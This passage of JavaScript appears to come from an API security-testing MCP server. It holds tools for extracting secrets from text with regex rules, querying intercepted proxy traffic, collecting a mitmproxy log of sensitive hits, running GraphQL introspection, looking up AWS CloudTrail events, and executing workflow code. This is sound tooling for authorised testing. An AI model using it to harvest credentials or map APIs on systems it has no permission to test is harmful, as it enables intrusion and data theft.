        case 'base64': return { output: Buffer.from(s, 'base64').toString('utf8') };
        case 'base64url': return { output: Buffer.from(s, 'base64url').toString('utf8') };
        case 'url': return { output: decodeURIComponent(s) };
        case 'hex': return { output: Buffer.from(s, 'hex').toString('utf8') };
        default: return { error: `Unknown decode type: ${type}` };
      }
    }
    return { error: `Unknown action: ${action}` };
  } catch (e) { return { error: e.message }; }
}

let _extractRulesCache = null;
async function loadExtractRules() {
  if (_extractRulesCache) return _extractRulesCache;
  const mod = await import('./extract-rules.js');
  _extractRulesCache = mod.default || [];
  return _extractRulesCache;
}
async function extractSecrets(args) {
  const { text = '', groups = [], maxPerRule = 50, maxTextLength = 300000 } = args;
  let s = String(text);
  let truncated = false;
  if (s.length > maxTextLength) { s = s.slice(0, maxTextLength); truncated = true; }

  let rules;
  try { rules = await loadExtractRules(); }
  catch (e) { return { error: 'failed to load extract-rules.js: ' + e.message }; }

  const wantGroup = Array.isArray(groups) && groups.length ? new Set(groups) : null;
  const findings = {};
  let total = 0, rulesRun = 0;
  const failed = [];

  for (const rule of rules) {
    if (wantGroup && !wantGroup.has(rule.group)) continue;
    let re, sflt;
    try {
      re = new RegExp(rule.regex, 'g' + (rule.sensitive ? '' : 'i'));   // HaE: sensitive => case-sensitive
      if (rule.sflt) sflt = new RegExp(rule.sflt, rule.sensitive ? '' : 'i');
    } catch { failed.push(rule.name); continue; }
    rulesRun++;
    let vals;
    try { vals = [...s.matchAll(re)].map(m => (m[0] || '').trim()); }
    catch { failed.push(rule.name + ' (match)'); continue; }
    if (sflt) vals = vals.filter(v => { try { return sflt.test(v); } catch { return true; } });
    vals = [...new Set(vals.filter(Boolean))].slice(0, maxPerRule);
    if (vals.length) {
      (findings[rule.group] ||= {})[rule.name] = { count: vals.length, sensitive: !!rule.sensitive, matches: vals };
      total += vals.length;
    }
  }

  return {
    total,
    rulesRun,
    ...(truncated ? { truncated: true, note: `text truncated to ${maxTextLength} chars` } : {}),
    ...(failed.length ? { rulesFailed: failed } : {}),
    findings
  };
}

async function diffResponses(args) {
  const { a = '', b = '', maxLines = 40 } = args;
  const crypto = await import('node:crypto');
  const sa = typeof a === 'string' ? a : JSON.stringify(a, null, 2);
  const sb = typeof b === 'string' ? b : JSON.stringify(b, null, 2);
  const h = x => crypto.createHash('sha256').update(x).digest('hex').slice(0, 16);
  const n = Math.min(sa.length, sb.length);
  let firstDiffAt = -1;
  for (let i = 0; i < n; i++) { if (sa[i] !== sb[i]) { firstDiffAt = i; break; } }
  if (firstDiffAt === -1 && sa.length !== sb.length) firstDiffAt = n;
  const la = sa.split('\n'), lb = sb.split('\n');
  const setA = new Set(la), setB = new Set(lb);
  return {
    identical: sa === sb,
    lenA: sa.length, lenB: sb.length,
    sha256A: h(sa), sha256B: h(sb),
    firstDiffAt,
    onlyInA: la.filter(l => !setB.has(l)).slice(0, maxLines),
    onlyInB: lb.filter(l => !setA.has(l)).slice(0, maxLines)
  };
}

async function trafficHttp(args, path) {
  const base = (args.apiBase || process.env.CYBERSTRIKE_BASE || 'http://127.0.0.1:8090').replace(/\/$/, '');
  const auth = args.authHeader || process.env.CYBERSTRIKE_AUTH || '';
  const url = base + path;
  const headers = { 'Accept': 'application/json' };
  if (auth) headers['Authorization'] = auth;
  const axios = await import('axios');
  try {
    const r = await axios.default({
      url, method: 'GET', headers, timeout: 15000, validateStatus: () => true,
      httpsAgent: new (await import('https')).Agent({ rejectUnauthorized: false })
    });
    if (r.status < 200 || r.status >= 300) return { status: r.status, error: typeof r.data === 'string' ? r.data.slice(0, 200) : JSON.stringify(r.data).slice(0, 200) };
    return r.data;
  } catch (e) { return { error: e.message }; }
}

async function trafficQuery(args) {
  const q = new URLSearchParams();
  const filters = ['projectId','host','method','statusMin','statusMax','search','contains','sinceMs'];
  const renames = { projectId: 'project', sinceMs: 'sinceMs' };
  for (const k of filters) {
    const v = args[k];
    if (v === undefined || v === null || v === '') continue;
    q.set(renames[k] || k, String(v));
  }
  if (args.limit) q.set('limit', String(args.limit));
  if (args.offset) q.set('offset', String(args.offset));
  const data = await trafficHttp(args, '/api/traffic/list?' + q.toString());
  if (data && data.entries) {
    return { total: data.total, count: data.entries.length, entries: data.entries };
  }
  return { error: 'failed to query traffic', detail: data };
}

async function trafficGet(args) {
  if (!args.id) return { error: 'id required' };
  const data = await trafficHttp(args, '/api/traffic/get?id=' + encodeURIComponent(args.id));
  return data;
}

async function trafficStats(args) {
  const data = await trafficHttp(args, '/api/traffic/stats');
  return data;
}

async function getSensitiveHits(args) {
  const { logPath, groups, sinceIso, limit = 0 } = args;
  const fs = await import('node:fs');
  const path = await import('node:path');
  const defaultPath = path.join(process.cwd(), 'recon', 'mitmproxy', 'sensitive.log');
  const file = logPath || process.env.PTS_SENSITIVE_LOG || defaultPath;
  if (!fs.existsSync(file)) {
    return { file, total: 0, note: 'no sensitive.log yet (mitmproxy-mcp has not produced hits, or path differs). Start a MITM run first.' };
  }
  const raw = fs.readFileSync(file, 'utf8');
  const lines = raw.split(/\r?\n/).filter(Boolean);
  const wantGroup = Array.isArray(groups) && groups.length ? new Set(groups) : null;
  const since = sinceIso ? Date.parse(sinceIso) : null;

  // Dedupe by (group, rule, match) and aggregate
  const seen = new Map(); // key -> {group, rule, count, firstTs, lastTs, sampleUrl, sampleStatus, match}
  for (const ln of lines) {
    let e; try { e = JSON.parse(ln); } catch { continue; }
    if (!e || e.type !== 'SENSITIVE_HIT') continue;
    if (wantGroup && !wantGroup.has(e.group)) continue;
    if (since && (!e.ts || Date.parse(e.ts) < since)) continue;
    const key = `${e.group}${e.rule}${e.match}`;
    const prev = seen.get(key);
    if (prev) {
      prev.count++;
      if (e.ts && (!prev.lastTs || e.ts > prev.lastTs)) prev.lastTs = e.ts;
      if (e.url) prev.sampleUrl = e.url;
    } else {
      seen.set(key, { group: e.group, rule: e.rule, match: e.match, count: 1, firstTs: e.ts, lastTs: e.ts, sampleUrl: e.url, status: e.status });
    }
  }
  let hits = [...seen.values()].sort((a, b) => b.count - a.count);
  if (limit > 0) hits = hits.slice(0, limit);

  // Group by rule group
  const byGroup = {};
  for (const h of hits) (byGroup[h.group] ||= []).push(h);
  return { file, total: hits.length, byGroup };
}

// GraphQL Introspection
async function graphqlIntrospect(args) {
  const { url, headers = {}, method = 'POST' } = args;

  const introspectionQuery = `
    query IntrospectionQuery {
      __schema {
        queryType { name }
        mutationType { name }
        subscriptionType { name }
        types {
          ...FullType
        }
        directives {
          name
          description
          locations
          args {
            ...InputValue
          }
        }
      }
    }

    fragment FullType on __Type {
      kind
      name
      description
      fields(includeDeprecated: true) {
        name
        description
        args {
          ...InputValue
        }
        type {
          ...TypeRef
        }
        isDeprecated
        deprecationReason
      }
      inputFields {
        ...InputValue
      }
      interfaces {
        ...TypeRef
      }
      enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
      }
    }

    fragment InputValue on __InputValue {
      name
      description
      type {
        ...TypeRef
      }
      defaultValue
    }

    fragment TypeRef on __Type {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
                ofType {
                  kind
                  name
                  ofType {
                    kind
                    name
                  }
                }
              }
            }
          }
        }
      }
    }
  `;

  const response = await sendHttpRequest({
    method,
    url,
    headers: { ...headers, 'Content-Type': 'application/json' },
    body: JSON.stringify({ query: introspectionQuery }),
    followRedirects: true
  });

  if (response.error) {
    return { error: response.error };
  }

  const data = typeof response.data === 'string' ? JSON.parse(response.data) : response.data;

  if (data.errors) {
    return { error: 'GraphQL introspection failed', details: data.errors };
  }

  return {
    schema: data.data?.__schema || null,
    typesCount: data.data?.__schema?.types?.length || 0,
    queryType: data.data?.__schema?.queryType?.name,
    mutationType: data.data?.__schema?.mutationType?.name
  };
}

// Cloud Audit Logs
async function getAuditLog(args) {
  const { provider, accessKey, secretKey, region, startTime, endTime, filter = {}, limit = 100 } = args;

  switch (provider) {
    case 'aws':
      return await getAwsCloudTrail(accessKey, secretKey, region, startTime, endTime, filter, limit);
    case 'aliyun':
      return await getAliyunActionTrail(accessKey, secretKey, region, startTime, endTime, limit);
    case 'gcp':
    case 'azure':
      return { error: `Provider '${provider}' is not implemented (only aws and aliyun are). For ${provider}, call its audit API directly via esRequest/httpRaw with your credentials.` };
    default:
      return { error: `Unsupported provider: ${provider}. Supported: aws, aliyun.` };
  }
}

async function getAwsCloudTrail(accessKey, secretKey, region, startTime, endTime, filter, limit) {
  // Simplified AWS CloudTrail lookup
  const { CloudTrailClient, LookupEventsCommand } = await import('@aws-sdk/client-cloudtrail');

  const client = new CloudTrailClient({
    region: region || 'us-east-1',
    credentials: { accessKeyId: accessKey, secretAccessKey: secretKey }
  });

  const command = new LookupEventsCommand({
    StartTime: startTime ? new Date(startTime) : new Date(Date.now() - 3600000),
    EndTime: endTime ? new Date(endTime) : undefined,
    MaxResults: limit
  });

  try {
    const response = await client.send(command);
    return {
      events: response.Events?.map(e => ({
        eventTime: e.EventTime,
        eventName: e.EventName,
        eventSource: e.EventSource,
        awsRegion: e.AwsRegion,
        sourceIP: e.CloudTrailEvent?.match(/"sourceIPAddress"\s*:\s*"([^"]+)"/)?.[1]
      })) || []
    };
  } catch (error) {
    return { error: error.message };
  }
}

async function getAliyunActionTrail(accessKey, secretKey, region, startTime, endTime, limit) {
  // Simplified Aliyun ActionTrail lookup
  return {
    error: 'Aliyun ActionTrail integration requires additional SDK setup. Use AWS CloudTrail or native API calls.'
  };
}

// Utility
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// ============================================================================
// SERVER SETUP
// ============================================================================

const server = new Server(
  { name: 'lansu-apitest', version: '1.0.0-embedded' },
  { capabilities: { tools: {} } }
);

server.setRequestHandler(ListToolsRequestSchema, async () => {
  return { tools };
});

const activeToolCalls = new Set();
server.setRequestHandler(CallToolRequestSchema, (request, extra) => {
  const call = handleToolRequest(request, extra);
  activeToolCalls.add(call);
  call.then(() => activeToolCalls.delete(call), () => activeToolCalls.delete(call));
  return call;
});

async function handleToolRequest(request, extra = {}) {
  const { name, arguments: args = {} } = request.params;

  try {
    const result = await executeTool(name, args, extra);
    return serializeToolResult(result);
  } catch (error) {
    return serializeToolResult({ success: false,
      error: typeof error?.message === 'string' ? error.message : 'Tool execution failed',
      type: typeof error?.name === 'string' ? error.name : 'ToolExecutionError' });
  }
}

// ===== Batch Execute Tools =====
async function batchExecuteTools(args,extra={}) {
  const { calls = [], concurrency = 3 } = args;

  if (!Array.isArray(calls) || calls.length === 0) {
    return { error: 'calls must be a non-empty array', results: [] };
  }

  // Real concurrency pool (worker model) — honours `concurrency` instead of firing all at once.
  const results = new Array(calls.length);
  const limit = Math.max(1, Math.min(Number(concurrency) || 3, 20));
  let idx = 0;
  async function worker() {
    while (idx < calls.length) {
      const i = idx++;
      const call = calls[i];
      if (!call || !call.name || !call.args) {
        results[i] = { error: 'Invalid call format, expected {name, args}' };
        continue;
      }
      try {
        results[i] = await executeTool(call.name, call.args,extra);
      } catch (err) {
        results[i] = { error: err.message, tool: call.name };
      }
    }
  }
  await Promise.all(Array.from({ length: Math.min(limit, calls.length) }, worker));

  return {
    results,
    total: results.length,
    concurrency: limit,
    timestamp: new Date().toISOString()
  };
}

// ===== Execute Workflow =====
async function executeWorkflowTool(args, signal) {
  const { code, context = {}, sessionId = 'default' } = args;

  if (signal?.aborted) return { success: false, error: 'Workflow canceled before dispatch',
    type: 'WorkflowCanceled', outcome: 'not_executed', executed: false };

  try {
    // Initialize session and load modules
    await workflowKernelManager.initSession(sessionId, context);

    // Execute workflow code
    const result = await workflowKernelManager.exec(sessionId, code, context, signal);

    return interpretWorkflowResult(result);
  } catch (error) {
    return { success: false, error: error.message, stack: error.stack?.substring(0, 500) };
  }
}

async function main() {
  const transport = new StdioServerTransport();
  // SDK close aborts response delivery. EOF therefore drains accepted requests
  // through their response writes before closing this transport or its kernels.
  const acceptedRequests = new Map();
  const finishRequest = id => {
    acceptedRequests.get(id)?.resolve();
    acceptedRequests.delete(id);
  };
  transport.onmessage = message => {
    if (message.method && message.id !== undefined) {
      let resolve;
      const promise = new Promise(done => { resolve = done; });
      acceptedRequests.set(message.id, { promise, resolve });
    } else if (message.method === 'notifications/cancelled') {
      finishRequest(message.params?.requestId);
    }
  };
  const flushOutput = () => new Promise((resolve, reject) => {
    process.stdout.write('', error => error ? reject(error) : resolve());
  });
  const send = transport.send.bind(transport);
  transport.send = async message => {
    try {
      await send(message);
      await flushOutput();
    } finally {
      if (!message.method && message.id !== undefined) finishRequest(message.id);
    }
  };
  let stopping = false;
  const shutdown = async () => {
    if (stopping) return;
    stopping = true;
    // Let SDK dispatch all messages parsed from the final stdin chunk.
    await new Promise(resolve => setImmediate(resolve));
    while (acceptedRequests.size || activeToolCalls.size) {
      await Promise.allSettled([...acceptedRequests.values()].map(entry => entry.promise).concat([...activeToolCalls]));
    }
    try { await flushOutput(); }
    finally {
      await workflowKernelManager.close();
      await transport.close();
    }
  };
  process.stdin.once('end', () => { shutdown().catch(error => console.error('MCP shutdown failed:', error.message)); });
  await server.connect(transport);
  console.error('API Testing Plus MCP Server started');
}

main().catch(console.error);
